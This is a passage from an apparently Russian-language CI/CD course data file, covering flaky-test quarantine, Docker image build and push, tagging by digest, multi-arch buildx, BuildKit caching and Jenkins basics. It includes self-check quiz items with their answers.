                  { id: 'b', text: 'CI-система покажет структурированный отчёт: сколько тестов, какие упали, ссылки на ошибки' },
                  { id: 'c', text: 'Заменяет coverage' },
                  { id: 'd', text: 'Это требование pytest' },
                ],
                correct: ['b'],
                explanation: 'Без --junitxml вы видите только «exit code 1» в логе. С JUnit XML GitHub/GitLab парсят отчёт и показывают «5 passed, 2 failed» прямо в PR.',
              },
            },
            {
              id: 'cd-l5-s4',
              title: 'Flaky-тесты в CI',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Флакающий тест (flaky) — падает «через раз» без изменений в коде. В CI это особенно больно: разработчики перестают доверять красным сборкам. Правильная стратегия — не «retry и забыть», а изолировать и починить.' },
                {
                  type: 'list',
                  items: [
                    'Retry (pytest-rerunfailures) маскирует проблему — не надо как «фикс»',
                    'Карантин: @pytest.mark.flaky или отдельный job для flaky-тестов',
                    'Метрика flaky rate: если > 2% — блокер релиза',
                    'Причины: гонки, тайминги, общий стейт, внешние API',
                    'В CI — только стабильные тесты; flaky — в nightly-сборку',
                  ],
                },
                { type: 'note', text: 'На собеседовании QA/DevOps: «что делать с flaky-тестами?» — правильный ответ: «изолировать в карантин, найти причину, починить; не полагаться на retry». Retry — временная мера на время починки, а не постоянная практика.' },
                {
                  type: 'p',
                  text: 'Flaky-тест выдаёт разные результаты на одном и том же коде. Вред не в одном ложном падении, а в статистике: если 10% прогонов красные случайно, команда перестаёт читать красный цвет, и настоящая регрессия проезжает вместе с «перезапустим». Поэтому flaky rate — метрика качества пайплайна, её считают как долю прогонов, где тест упал, а на ретрае прошёл, и держат ниже 1–2%.',
                },
                {
                  type: 'table',
                  caption: 'Причина → симптом → лечение',
                  head: ['Причина', 'Как выглядит', 'Что делать'],
                  rows: [
                    ['Гонка с асинхронностью', 'падает на быстрой машине', 'явные ожидания, expect.poll, без sleep'],
                    ['Общий стейт между тестами', 'падает при смене порядка', 'фикстуры function scope, своя БД или схема'],
                    ['Время и таймзоны', 'падает ночью и на границе месяца', 'freezegun, TZ=UTC, никаких now() в ожиданиях'],
                    ['Внешний API', '5xx и таймауты', 'стабы, запись/воспроизведение, ретрай только транспорта'],
                    ['Ресурсы и порты', 'Address already in use', 'динамические порты, изоляция воркеров'],
                    ['Случайный порядок/seed', 'падает на другом seed', 'фиксированный seed, отчёт о нём в лог'],
                    ['Анимации UI', 'клик не попал в кнопку', 'отключение анимаций, waitFor, стабильные локаторы'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Карантин вместо бесконечных ретраев',
                  lang: 'bash',
                  code: '# PR-пайплайн: только стабильные тесты, без ретраев\npytest -m "not quarantine" -q --maxfail=1\n\n# Ночной job: карантин, ретрай только на транспорте и с задержкой\npytest -m quarantine -q \\\n  --reruns 2 --reruns-delay 5 \\\n  --only-rerun "Timeout|ConnectionError"\n\n# Отчёт: сколько тестов «мигало»\npytest -m quarantine -q --junitxml=reports/quarantine.xml',
                },
                {
                  type: 'note',
                  text: 'Политика, которая работает: тест уходит в карантин с тикетом и сроком (например, 2 недели), PR блокируется только на стабильном наборе, а карантинный job не влияет на merge. Ретрай допустим как диагностика — он показывает, что тест нестабилен, но не делает его зелёным по смыслу. «Перезапускать, пока не станет зелёным» — прямая дорога к тому, что пайплайн перестанут замечать.',
                },
              ],
            },
            {
              id: 'cd-l5-s5',
              title: 'Проверь себя: flaky',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что делать с тестом, который падает «через раз»?',
                options: [
                  { id: 'a', text: 'Оставить как есть — вреда нет' },
                  { id: 'b', text: 'Изолировать в карантин (@flaky) и починить: найти причину (гонки, тайминги, стейт)' },
                  { id: 'c', text: 'Удалить навсегда' },
                  { id: 'd', text: 'Обернуть в retry и забыть' },
                ],
                correct: ['b'],
                explanation:
                  'Flaky-тест подрывает доверие ко всему набору: команда перестаёт смотреть на красные сборки. Правильно — изолировать (skip с причиной / @flaky) и починить. Retry (d) — временная мера, а не фикс: он маскирует баг.',
              },
            },
          ],
        },
        {
          id: 'cd-l6',
          title: 'Docker в CI: сборка и публикация',
          minutes: 35,
          steps: [
            {
              id: 'cd-l6-s1',
              title: 'Сборка и пуш в registry',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'build-push-action в GitHub Actions',
                  code: 'name: Build and push\non:\n  push:\n    branches: [main]\n    tags: ["v*"]\n\njobs:\n  build:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n      packages: write\n    steps:\n      - uses: actions/checkout@v4\n      - uses: docker/setup-buildx-action@v3\n      - name: Login to GHCR\n        uses: docker/login-action@v3\n        with:\n          registry: ghcr.io\n          username: ${{ github.actor }}\n          password: ${{ secrets.GITHUB_TOKEN }}\n      - name: Build and push\n        uses: docker/build-push-action@v6\n        with:\n          context: .\n          push: ${{ github.event_name != \'pull_request\' }}\n          tags: |\n            ghcr.io/${{ github.repository }}:${{ github.sha }}\n            ghcr.io/${{ github.repository }}:latest\n          cache-from: type=gha\n          cache-to: type=gha,mode=max',
                },
                {
                  type: 'list',
                  items: [
                    'permissions: packages: write — GITHUB_TOKEN получает права на GHCR',
                    'setup-buildx — multi-platform и продвинутый кэш',
                    'push: false на PR — не пушить из PR (только проверка сборки)',
                    'cache-from: type=gha — кэш слоёв в GitHub Actions',
                    'Теги: git SHA (неизменный) + latest (плавающий)',
                  ],
                },
                { type: 'note', text: 'Не пушить образ на каждый PR. На PR — build с push: false. Push — только в main и на теги v*.' },
                {
                  type: 'p',
                  text: 'Пуш состоит из четырёх шагов: собрать образ, назначить неизменяемый тег, аутентифицироваться в registry, отправить. Аутентификация — самое хрупкое место. Для GHCR достаточно GITHUB_TOKEN с permissions: packages: write, для внешних registry нужны либо секреты, либо (лучше) OIDC с короткоживущими кредами. Пароль передавайте только через --password-stdin: аргумент командной строки виден в ps и попадает в логи.',
                },
                {
                  type: 'code',
                  caption: 'Разные registry — разный логин',
                  lang: 'bash',
                  code: '# ECR: токен из временных кредов, полученных по OIDC\naws ecr get-login-password --region eu-west-1 \\\n  | docker login --username AWS --password-stdin \\\n      123456789012.dkr.ecr.eu-west-1.amazonaws.com\n\n# Docker Hub: токен из секрета, не пароль аккаунта\necho "$DOCKERHUB_TOKEN" | docker login -u "$DOCKERHUB_USER" --password-stdin\n\n# Собрали, запушили и запомнили digest — он неизменяем, в отличие от тега\ndocker buildx build --push -t ghcr.io/org/app:1.4.2 .\ndocker buildx imagetools inspect ghcr.io/org/app:1.4.2 | head -20',
                },
                {
                  type: 'table',
                  caption: 'Куда пушить и чем платить',
                  head: ['Registry', 'Аутентификация', 'Особенности'],
                  rows: [
                    ['GHCR', 'GITHUB_TOKEN с packages: write', 'бесплатно для публичных, квота на storage'],
                    ['Docker Hub', 'access token, не пароль', 'лимиты на pull, private — платно'],
                    ['AWS ECR', 'OIDC или IAM-роль', 'можно включить immutable tags'],
                    ['Artifact Registry', 'OIDC / service account', 'пришёл на смену GCR'],
                    ['ACR', 'service principal или OIDC', 'интеграция с Azure RBAC'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Пушьте только из доверенных ref-ов: main и теги. PR собирает образ с push: false — цель проверить Dockerfile, а не засорить registry. Включайте provenance и SBOM (в build-push-action это provenance: true и sbom: true): они добавляют аттестации, по которым потом можно доказать, из какого коммита и каким пайплайном собран образ.',
                },
              ],
            },
            {
              id: 'cd-l6-s2',
              title: 'Стратегия тегов и версий',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'docker/metadata-action — авто-теги',
                  code: '- name: Docker metadata\n  id: meta\n  uses: docker/metadata-action@v5\n  with:\n    images: ghcr.io/${{ github.repository }}\n    tags: |\n      type=ref,event=branch\n      type=ref,event=pr\n      type=semver,pattern={{version}}\n      type=semver,pattern={{major}}.{{minor}}\n      type=sha,prefix=sha-,format=short\n      type=raw,value=latest,enable={{is_default_branch}}\n\n- uses: docker/build-push-action@v6\n  with:\n    context: .\n    push: true\n    tags: ${{ steps.meta.outputs.tags }}\n    labels: ${{ steps.meta.outputs.labels }}',
                },
                {
                  type: 'table',
                  caption: 'Что создаст metadata-action',
                  head: ['Событие', 'Теги'],
                  rows: [
                    ['push в main', 'main, sha-abc1234, latest'],
                    ['push в feature/x', 'feature-x, sha-def5678'],
                    ['PR #42', 'pr-42'],
                    ['тег v1.4.2', '1.4.2, 1.4, sha-ghi9012, latest'],
                  ],
                },
                { type: 'note', text: 'metadata-action — стандарт индустрии. Не пишите теги руками: легко ошибиться, забыть latest, сделать невалидный semver.' },
                {
                  type: 'p',
                  text: 'Тег — это указатель, digest — это содержимое. app:latest сегодня может означать один образ, завтра другой, а app@sha256:... всегда означает ровно один и тот же слой. Отсюда рабочий порядок: собрать один раз, навесить несколько читаемых тегов, а в манифесты деплоя записывать digest. Semver удобен людям и политикам обновления, но воспроизводимый откат даёт только digest: «откатились на предыдущий тег» ломается, если тег уже перезаписан.',
                },
                {
                  type: 'table',
                  caption: 'Стратегии тегирования',
                  head: ['Стратегия', 'Пример', 'Когда', 'Риск'],
                  rows: [
                    ['Git SHA', 'sha-1a2b3c4', 'трассировка до коммита', 'не сортируется и нечитаем'],
                    ['Semver', '1.4.2, 1.4', 'релизы для пользователей', 'нужен git-тег и ручной бамп'],
                    ['Ветка', 'main, feature-x', 'dev и staging', 'перезапись на каждом пуше'],
                    ['latest', 'latest', 'локальные эксперименты', 'плавающий, в прод нельзя'],
                    ['Дата', 'nightly-2026-12-03', 'ночные сборки', 'мусор и коллизии'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Продвижение и откат по digest, без пересборки',
                  lang: 'bash',
                  code: '# продвинуть уже проверенный образ на stable\ndocker buildx imagetools create \\\n  --tag ghcr.io/org/app:stable \\\n  ghcr.io/org/app@sha256:6f1c9e...e9\n\n# откат — тот же приём с прошлым digest\ndocker buildx imagetools create \\\n  --tag ghcr.io/org/app:stable \\\n  ghcr.io/org/app@sha256:0a2b77...11\n\n# что реально лежит под тегом\ndocker buildx imagetools inspect ghcr.io/org/app:stable',
                },
                {
                  type: 'note',
                  text: 'docker/metadata-action по умолчанию сам добавляет latest — если это не нужно, ставьте flavor: latest=false и включайте latest только для default-ветки через type=raw,value=latest,enable={{is_default_branch}}. Вместе с тегами он проставляет OCI-лейблы (source, revision, created), по которым потом видно, из какого коммита собран образ. И держите retention: без политики очистки registry за год превращается в свалку на терабайт.',
                },
              ],
            },
            {
              id: 'cd-l6-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Почему на PR обычно ставят `push: false` при сборке Docker-образа?',
                options: [
                  { id: 'a', text: 'Docker не работает на PR' },
                  { id: 'b', text: 'PR не должен пушить в registry: засоряет место, может сломать latest; достаточно проверить сборку' },
                  { id: 'c', text: 'Это ускоряет сборку в 10 раз' },
                  { id: 'd', text: 'PR не имеет доступа к registry' },
                ],
                correct: ['b'],
                explanation: 'На PR — задача «проверить, что Dockerfile валиден». Push в registry на каждый PR засоряет место, может перезаписать тег latest. Push — только в main и на теги.',
              },
            },
            {
              id: 'cd-l6-s4',
              title: 'Multi-arch и buildx',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Образ, собранный на amd64, не запустится на Apple Silicon (arm64) или Raspberry Pi. Multi-arch образ содержит варианты под обе архитектуры; Docker сам выбирает нужный при pull. Требует buildx + QEMU (эмуляция) или arm-раннер.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Multi-arch в GitHub Actions',
                  code: '- uses: docker/setup-qemu-action@v3      # эмуляция arm64\n- uses: docker/setup-buildx-action@v3\n\n- uses: docker/build-push-action@v6\n  with:\n    context: .\n    platforms: linux/amd64,linux/arm64\n    push: true\n    tags: ghcr.io/myorg/myapp:1.4.2',
                },
                {
                  type: 'list',
                  items: [
                    'setup-qemu-action — эмулятор для кросс-архитектурной сборки',
                    'platforms: linux/amd64,linux/arm64 — две архитектуры в одном теге',
                    'QEMU замедляет arm64-сборку в 2–5 раз',
                    'Self-hosted arm-раннер — быстрее, но дороже',
                    'Для Go/Rust — кросс-компиляция (без QEMU), для Python/Node — QEMU',
                  ],
                },
                { type: 'note', text: 'На собеседовании DevOps: «Как собрать образ под Mac и Linux одновременно?» — ответ: docker buildx build --platform linux/amd64,linux/arm64 --push. Без buildx — никак.' },
                {
                  type: 'p',
                  text: 'Multi-arch образ — это не «толстый» образ, а индекс (manifest list в OCI-терминах): один тег указывает на набор манифестов, по одному на платформу, и клиент при pull выбирает подходящий. buildx собирает обе платформы и пушит индекс, но для этого нужен драйвер docker-container: стандартный docker-драйвер строит только локальную платформу. Флаг --load тоже работает лишь для одной платформы — многоархитектурный результат либо пушится в registry, либо сохраняется в OCI-архив.',
                },
                {
                  type: 'table',
                  caption: 'Как получить arm64 и amd64',
                  head: ['Подход', 'Скорость', 'Что нужно', 'Когда выбирать'],
                  rows: [
                    ['QEMU-эмуляция', 'медленно, в 2–5 раз', 'setup-qemu-action', 'Python и Node, простые сборки'],
                    ['Нативный arm-runner', 'быстро', 'ubuntu-24.04-arm или self-hosted', 'Rust, Go, C++, тяжёлая компиляция'],
                    ['Кросс-компиляция', 'быстро', 'BUILDPLATFORM и TARGETARCH в Dockerfile', 'статические бинари без QEMU'],
                    ['Remote BuildKit', 'средне', 'отдельный buildkitd', 'общий кэш между агентами'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Сборка индекса и проверка результата',
                  lang: 'bash',
                  code: '# драйвер docker-container умеет manifest list; дефолтный docker — нет\ndocker buildx create --name multi --driver docker-container --use\ndocker buildx build \\\n  --platform linux/amd64,linux/arm64 \\\n  --tag ghcr.io/org/app:1.4.2 --push .\n\ndocker buildx imagetools inspect ghcr.io/org/app:1.4.2\ndocker run --rm --platform linux/arm64 ghcr.io/org/app:1.4.2 uname -m   # aarch64',
                },
                {
                  type: 'note',
                  text: 'QEMU отлично работает для интерпретируемых языков и плохо — для компиляции: pip и npm-пакеты с нативными расширениями собираются в разы дольше и упираются в память runner-а. Хитрость для компилируемых языков — собирать на BUILDPLATFORM и кросс-компилировать под TARGETARCH: в Dockerfile это выглядит как FROM --platform=$BUILDPLATFORM golang AS build и ARG TARGETARCH. Кэш buildx тоже стоит разделять по платформам, иначе arm64 переиспользует слои amd64 и пересобирает всё заново.',
                },
              ],
            },
            {
              id: 'cd-l6-s5',
              title: 'Проверь себя: multi-arch',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что нужно для multi-arch сборки в CI?',
                options: [
                  { id: 'a', text: 'setup-buildx-action' },
                  { id: 'b', text: 'setup-qemu-action (для эмуляции arm64 на amd64-раннере)' },
                  { id: 'c', text: 'Два разных Dockerfile для каждой архитектуры' },
                  { id: 'd', text: 'Флаг platforms: linux/amd64,linux/arm64' },
                ],
                correct: ['a', 'b', 'd'],
                explanation:
                  'buildx (a), QEMU (b) и platforms (d) — обязательны. Один Dockerfile — смысл multi-arch: одинаковый рецепт, разные бинарники. Два Dockerfile (c) — антипаттерн. Для arm-раннера QEMU не нужен.',
              },
            },
          ],
        },
        {
          id: 'cd-l12',
          title: 'Docker buildx: multi-arch и кэш в CI',
          minutes: 35,
          steps: [
            {
              id: 'cd-l12-s1',
              title: 'Multi-arch: зачем и как',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Образ, собранный на Intel/AMD (amd64), не запустится на Apple Silicon (arm64) и на Raspberry Pi. Multi-arch образ содержит несколько вариантов под одной «крышей» (manifest list), и Docker сам выбирает нужный на конкретной машине.' },
                {
                  type: 'mermaid',
                  caption: 'Multi-arch сборка: один тег — два образа',
                  code: 'graph LR\n    Src["Один Dockerfile"] --> Buildx["buildx<br/>--platform amd64,arm64"]\n    Buildx --> A1["linux/amd64"]\n    Buildx --> A2["linux/arm64"]\n    A1 --> Manifest["Manifest list<br/>myapp:1.4.2"]\n    A2 --> Manifest\n    Manifest --> Registry[("Registry")]\n    Registry --> Mac["Mac M3<br/>→ arm64"]\n    Registry --> Server["Linux x86<br/>→ amd64"]',
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Multi-arch в GitHub Actions',
                  code: '- uses: docker/setup-qemu-action@v3      # эмуляция arm64 на amd64-раннере\n- uses: docker/setup-buildx-action@v3\n\n- uses: docker/build-push-action@v6\n  with:\n    context: .\n    platforms: linux/amd64,linux/arm64\n    push: true\n    tags: ghcr.io/myorg/myapp:1.4.2',
                },
                { type: 'note', text: 'На собеседовании DevOps: «Как собрать образ под Mac и Linux одновременно?» — ответ: docker buildx build --platform linux/amd64,linux/arm64 --push. Без buildx — никак.' },
                {
                  type: 'p',
                  text: 'Мультиарх-образ — это не два тега, а индекс (manifest list) с digest-ами: registry хранит отдельные manifest-ы под linux/amd64 и linux/arm64 плюс индекс, который на них ссылается. docker pull выбирает manifest по os/arch клиента, поэтому один тег app:1.0 работает и на x86-сервере, и на Mac M-серии. Собирается это одной командой: docker buildx build --platform linux/amd64,linux/arm64 -t app:1.0 --provenance=true --sbom=true --push . — флаг --push обязателен, потому что мультиплатформенный результат нельзя загрузить в локальный Docker. Состав проверяется через docker buildx imagetools inspect app:1.0: там видно платформы, digest каждой и общий digest индекса — именно его и надо пиннить в Kubernetes.',
                },
                {
                  type: 'table',
                  caption: 'Как получить arm64-образ',
                  head: ['Способ', 'Скорость', 'Сложность', 'Когда'],
                  rows: [
                    ['QEMU (setup-qemu-action)', 'в 5–20 раз медленнее нативной', 'низкая: флаг platforms', 'редкие сборки, Python/Node без нативной компиляции'],
                    ['Нативный arm64-runner', 'как обычная сборка', 'нужен пул arm-раннеров', 'много arm-сборок, тяжёлая компиляция'],
                    ['Кросс-компиляция (BUILDPLATFORM + TARGETARCH)', 'почти нативная, максимум', 'средняя: Dockerfile должен уметь cross-build', 'Go/Rust/C++ с тулчейном под целевую арх'],
                    ['Собрать по отдельности + imagetools create', 'нативно на каждой арх', 'высокая: два job-а и склейка digest-ов', 'когда QEMU не тянет, а Dockerfile один'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Dockerfile с кросс-компиляцией: сборка на BUILDPLATFORM, бинарник под TARGETARCH',
                  lang: 'text',
                  code: '# syntax=docker/dockerfile:1.7\nFROM --platform=$BUILDPLATFORM golang:1.23 AS build\nARG TARGETOS TARGETARCH\nWORKDIR /src\nCOPY go.mod go.sum ./\nRUN go mod download\nCOPY . .\nRUN CGO_ENABLED=0 GOOS=$TARGETOS GOARCH=$TARGETARCH \\\n    go build -trimpath -ldflags="-s -w" -o /out/app ./cmd/app\n\nFROM gcr.io/distroless/static-debian12:nonroot\nCOPY --from=build /out/app /app\nENTRYPOINT ["/app"]',
                },
                {
                  type: 'note',
                  text: 'Подпись и SBOM привязаны к конкретному артефакту: cosign подписывает digest, а не тег, поэтому деплой должен ссылаться на sha256-индекс, иначе проверка подписи пропустит перезаписанный тег. Это и есть pin by digest в supply chain: тег — удобная ссылка, digest — неизменяемый факт. Для отдельных платформ digest другой, поэтому при проверке указывайте платформу явно.',
                },
              ],
            },
            {
              id: 'cd-l12-s2',
              title: 'Кэш между сборками: registry и GHA',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Каждый job в CI стартует на чистой машине. Без внешнего кэша все слои собираются заново — 5 минут на каждый push. Решение: вынести кэш в registry или в хранилище CI.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'GHA cache (быстро, только в GitHub)',
                  code: '- uses: docker/build-push-action@v6\n  with:\n    context: .\n    push: true\n    tags: ghcr.io/myorg/myapp:1.4.2\n    cache-from: type=gha\n    cache-to: type=gha,mode=max\n\n# mode=max — кэшировать все слои, включая промежуточные стадии\n# mode=min (по умолчанию) — только финальные слои',
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Registry cache (универсально, любой CI)',
                  code: '- uses: docker/build-push-action@v6\n  with:\n    context: .\n    push: true\n    tags: ghcr.io/myorg/myapp:1.4.2\n    cache-from: type=registry,ref=ghcr.io/myorg/myapp:buildcache\n    cache-to: type=registry,ref=ghcr.io/myorg/myapp:buildcache,mode=max',
                },
                { type: 'note', text: 'mode=max даёт лучший hit rate для multi-stage Dockerfile: без него промежуточные стадии (build-стадия с компиляторами) не кэшируются, и каждый раз всё пересобирается.' },
                {
                  type: 'p',
                  text: 'Кэш BuildKit — не «папка с образом», а набор слоёв, адресуемых по digest-ам инструкций и содержимого файлов. Бэкенд определяет, где слои лежат и кто их видит: gha — в сервисе GitHub Actions (10 ГБ на репозиторий, вытеснение старых записей), registry — в вашем registry как OCI-артефакт, local — на диске раннера, inline — внутри самого образа. Для multi-stage сборок критичен mode=max: без него промежуточные стадии не уезжают в кэш.',
                },
                {
                  type: 'code',
                  caption: 'PR читает кэш main, но не пишет в него',
                  lang: 'yaml',
                  code: 'jobs:\n  build:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n      packages: write\n    steps:\n      - uses: actions/checkout@v4\n      - uses: docker/setup-buildx-action@v3\n\n      - name: Build (PR) — только проверка\n        if: github.event_name == \'pull_request\'\n        uses: docker/build-push-action@v6\n        with:\n          context: .\n          push: false\n          cache-from: |\n            type=registry,ref=ghcr.io/myorg/app:buildcache\n            type=gha,scope=app\n\n      - name: Build and push (main)\n        if: github.ref == \'refs/heads/main\'\n        uses: docker/build-push-action@v6\n        with:\n          context: .\n          push: true\n          tags: ghcr.io/myorg/app:${{ github.sha }}\n          cache-from: |\n            type=registry,ref=ghcr.io/myorg/app:buildcache\n            type=gha,scope=app\n          cache-to: |\n            type=registry,ref=ghcr.io/myorg/app:buildcache,mode=max,ignore-error=true\n            type=gha,scope=app,mode=max',
                },
                {
                  type: 'table',
                  caption: 'Бэкенды кэша и их ограничения',
                  head: ['Бэкенд', 'Где живёт', 'Плюс', 'Ограничение'],
                  rows: [
                    ['inline', 'внутри образа, в теге', 'не нужен отдельный ref, работает везде', 'только mode=min, только финальная стадия'],
                    ['registry', 'OCI-артефакт в registry', 'общий для любых CI, переживает runner', 'трафик registry, нужен доступ на push и pull'],
                    ['gha', 'кэш-сервис GitHub', 'быстро, не нужен registry', 'лимит 10 ГБ на репозиторий, только GitHub'],
                    ['local', 'диск self-hosted runner', 'максимальная скорость без сети', 'привязан к машине, чистится вручную'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Кэш-отравление: GHA-кэш привязан к ветке, поэтому PR обычно не может подменить кэш main. Но cache-to с общим registry-ref пишут все, у кого есть push — не давайте форкам доступ к buildcache main. ignore-error=true не даёт переполнению кэша уронить сборку, а явный scope не даёт разным образам делить один namespace и вытеснять друг друга. И отдельно про секреты: ARG с токеном попадает в историю образа и в кэш, а mode=max выкладывает промежуточные стадии в registry. Передавайте секреты только через --secret (BuildKit secrets) — они не становятся слоем и не уезжают в кэш; в build-push-action это secret-files или secrets.',
                },
              ],
            },
            {
              id: 'cd-l12-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Зачем нужен setup-qemu-action при multi-arch сборке?',
                options: [
                  { id: 'a', text: 'Ускоряет сборку' },
                  { id: 'b', text: 'Позволяет собирать образ для другой архитектуры (arm64) на amd64-раннере через эмуляцию' },
                  { id: 'c', text: 'Нужен для кэша' },
                  { id: 'd', text: 'Заменяет buildx' },
                ],
                correct: ['b'],
                explanation: 'QEMU — эмулятор: на amd64-раннере он позволяет выполнять arm64-инструкции. Без него buildx для linux/arm64 не соберёт. С self-hosted arm-раннером QEMU не нужен — там нативная сборка.',
              },
            },
            {
              id: 'cd-l12-s4',
              title: 'Почему кэш не работает: диагностика',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Кэш ломается чаще, чем кажется. Классические причины: изменился порядок COPY, добавили ARG перед установкой зависимостей, base image обновился, или `cache-to` настроен с `mode=min` (не кэширует промежуточные стадии).' },
                {
                  type: 'list',
                  items: [
                    'COPY . . до COPY requirements.txt — любая правка кода ломает кэш зависимостей',
                    'ARG VERSION перед RUN pip install — меняется версия → ломается кэш',
                    'FROM python:3.12 (плавающий тег) — обновился минорный тег → кэш не совпадает',
                    'mode=min вместо mode=max — промежуточные стадии не кэшируются',
                    'Cache backend не настроен (cache-from без cache-to) — кэш никогда не пишется',
                  ],
                },
                { type: 'note', text: 'Правило: `docker buildx build --progress=plain` покажет, какие слои CACHED, а какие пересобираются. Это первое, что нужно делать, когда сборка «внезапно» замедлилась. В GitHub Actions — включите `--progress=plain` через build-args.' },
                {
                  type: 'p',
                  text: 'Диагностика начинается с вопроса «какой слой пересобирается», а не «почему Docker тормозит». --progress=plain печатает для каждой инструкции CACHED или её digest; если слой не CACHED, смотрите, что изменилось во входе: содержимое COPY, значение ARG, digest базового образа или сама строка инструкции. BuildKit не смотрит на mtime файлов, но смотрит на их содержимое и права, поэтому «я только тронул файл» — не причина пересборки, а «я поменял права» — причина.',
                },
                {
                  type: 'code',
                  caption: 'Пять команд, которые отвечают на вопрос «почему не кэш»',
                  lang: 'bash',
                  code: '# 1. какие слои взяты из кэша, какие собраны заново\ndocker buildx build --progress=plain -t app:debug . 2>&1 | grep -E \'CACHED|RUN|COPY\'\n\n# 2. пересобрать только стадию build, остальное — из кэша\ndocker buildx build --no-cache-filter=build --progress=plain -t app:debug .\n\n# 3. менялся ли digest базового образа\ndocker buildx imagetools inspect python:3.12-slim | grep Digest\n\n# 4. чем занят кэш и сколько он весит\ndocker buildx du --verbose\n\n# 5. история слоёв готового образа\ndocker history --no-trunc app:debug',
                },
                {
                  type: 'table',
                  caption: 'Симптом → причина → действие',
                  head: ['Симптом', 'Вероятная причина', 'Что делать'],
                  rows: [
                    ['Все слои пересобираются каждый раз', 'нет cache-from или кэш не пишется', 'проверить cache-to, права на registry, mode=max'],
                    ['Переустанавливаются зависимости', 'COPY . . стоит выше COPY requirements.txt', 'сначала lock-файл, потом код'],
                    ['Промежуточная стадия не кэшируется', 'mode=min', 'cache-to с mode=max'],
                    ['То быстро, то медленно', 'GHA-кэш вытесняется (10 ГБ), разные scope', 'явный scope, registry-кэш для тяжёлых сборок'],
                    ['После --pull всё пересобралось', 'обновился digest base image', 'пинить base по digest или принять пересборку'],
                  ],
                },
                {
                  type: 'note',
                  text: '--pull всегда тянет свежий тег и может обнулить кэш; без --pull сборка воспроизводимее, но base может быть устаревшим. Компромисс: в PR — без --pull (скорость), в nightly — с --pull и пересборкой, чтобы поймать обновления безопасности. И не путайте «кэш не работает» с «registry медленно отдаёт слои»: --progress=plain покажет CACHED, но время всё равно уйдёт на скачивание.',
                },
              ],
            },
            {
              id: 'cd-l12-s5',
              title: 'Проверь себя: кэш',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что ломает кэш сборки Docker-образа?',
                options: [
                  { id: 'a', text: 'COPY . . перед pip install (код меняется — кэш ломается)' },
                  { id: 'b', text: 'Изменение requirements.txt' },
                  { id: 'c', text: 'mode=min вместо mode=max для multi-stage Dockerfile' },
                  { id: 'd', text: 'Изменение файла ПОСЛЕ pip install (ниже по Dockerfile)' },
                ],
                correct: ['a', 'b', 'c'],
                explanation:
                  'COPY . . выше pip (a), изменение requirements.txt (b) и mode=min (c) — ломают кэш. Изменение файла ниже pip install (d) ломает только слои после него, кэш самого pip остаётся.',
              },
            },
          ],
        },
        {
          id: 'cd-l18',
          title: 'Jenkins: Jenkinsfile и declarative pipeline',
          minutes: 35,
          steps: [
            {
              id: 'cd-l18-s1',
              title: 'Зачем Jenkins в 2025',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Jenkins — старейший (2011) и до сих пор самый распространённый self-hosted CI/CD в enterprise. Банки, телеком, госсектор, крупные корпорации — часто «у нас Jenkins, потому что так исторически сложилось, и он работает». На собеседовании в таких компаниях Jenkins — обязательный пункт.' },
                { type: 'p', text: 'Плюсы Jenkins: полностью self-hosted (важно для закрытых контуров), огромная экосистема плагинов (1800+), любая кастомизация, бесплатно. Минусы: требует администрирования, устаревший UI, «свой язык» Groovy, безопасность целиком на вас.' },
                { type: 'note', text: 'На собеседовании DevOps/Platform: «С какими CI работали?» — упомянуть Jenkins обязательно. Даже если работали только с GitHub Actions — знать, что такое Jenkinsfile и stages, стоит.' },
                {
                  type: 'p',
                  text: 'Jenkins — это controller (веб-UI, планировщик, конфигурация, плагины) и агенты, которые выполняют job-ы. Controller не должен собирать код: его задача — раздавать задачи и хранить состояние, а сборка на controller превращает компрометацию пайплайна в компрометацию всего CI. Агент подключается по SSH или inbound-агентом (JNLP/WebSocket), имеет executors (обычно по числу ядер) и workspace на диске. Всё это описывается в конфигурации как код: Jenkinsfile в репозитории, Job DSL или configuration-as-code.',
                },
                {
                  type: 'table',
                  caption: 'Из чего состоит Jenkins',
                  head: ['Компонент', 'Роль', 'Типичная ошибка'],
                  rows: [
                    ['Controller', 'UI, планирование, конфигурация, плагины', 'запускать сборки на нём (numExecutors > 0)'],
                    ['Agent', 'исполняет steps в своём workspace', 'один общий агент для prod и PR'],
                    ['Executor', 'слот выполнения на агенте', 'executors > CPU: таймауты и OOM'],
                    ['Workspace', 'каталог job-а на агенте', 'не чистится: старые артефакты и секреты'],
                    ['Plugin', 'git, docker, kubernetes, junit, credentials', 'автообновление без проверки совместимости'],
                    ['Jenkinsfile', 'пайплайн как код в SCM', 'логика в UI-job вместо репозитория'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Почему Jenkins жив: закрытый контур без доступа к github.com, парк агентов с GPU и лицензионным ПО, десятки legacy-job, привычные плагины и полный контроль над данными. Цена — обновления Java и самого Jenkins, CVE в плагинах, Groovy-песочница, ротация агентов и дежурство. Это отдельная роль, а не «поставили и забыли»; в TCO входят человеко-часы на патчи и разбор падений плагинов после апгрейда.',
                },
                {
                  type: 'note',
